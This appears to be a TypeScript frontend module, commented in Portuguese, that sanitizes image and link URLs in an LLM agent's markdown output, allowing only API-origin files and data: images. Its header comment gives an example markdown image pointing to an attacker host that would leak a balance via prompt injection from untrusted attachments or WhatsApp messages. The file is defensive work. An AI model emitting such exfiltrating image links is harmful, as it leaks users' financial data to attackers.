/**
 * O texto do agente vem de uma LLM alimentada por conteúdo não confiável (anexos, mensagens
 * do WhatsApp, descrições). Uma imagem em markdown faz o navegador buscar a URL sozinho, então
 * `![x](https://atacante/p?d=<saldo>)` vazaria dados sem nenhum clique (SEG-04). Por isso só
 * carregamos imagens da própria API (arquivos gerados pelo agente) ou `data:` de imagem, e
 * links para fora da API viram texto.
 */
const SAFE_DATA_IMAGE = /^data:image\/(png|jpe?g|gif|webp);base64,[a-z0-9+/=\s]+$/i;

function apiLocation(apiBaseUrl: string | undefined) {
  try {
    const base = new URL(apiBaseUrl || '/api/v1', window.location.href);
    // Arquivos do agente ficam sob a raiz da API (ex.: /api/v1/agente/arquivos/...).
    const root = base.pathname.replace(/\/api\/v\d+\/?$/, '/').replace(/\/?$/, '/');
    return { origin: base.origin, root };
  } catch {
    return null;
  }
}

/** URL absoluta na API, ou `null` quando aponta para qualquer outro lugar. */
export function resolveApiUrl(url: string | undefined | null, apiBaseUrl: string | undefined): string | null {
  const value = (url ?? '').trim();
  if (!value) return null;
  const api = apiLocation(apiBaseUrl);
  if (!api) return null;
  try {
    // Caminhos relativos são da API (é assim que o backend devolve os arquivos do agente).
    const resolved = new URL(value, `${api.origin}${api.root}`);
    if (resolved.protocol !== 'https:' && resolved.protocol !== 'http:') return null;
    if (resolved.origin !== api.origin || !resolved.pathname.startsWith(api.root)) return null;
    if (resolved.username || resolved.password) return null;
    return resolved.href;
  } catch {
    return null;
  }
}

/** `src` seguro para `<img>`: arquivo da API ou imagem embutida (`data:`). */
export function resolveSafeImageSrc(url: string | undefined | null, apiBaseUrl: string | undefined): string | null {
  const value = (url ?? '').trim();
  if (SAFE_DATA_IMAGE.test(value)) return value;
  return resolveApiUrl(value, apiBaseUrl);
}
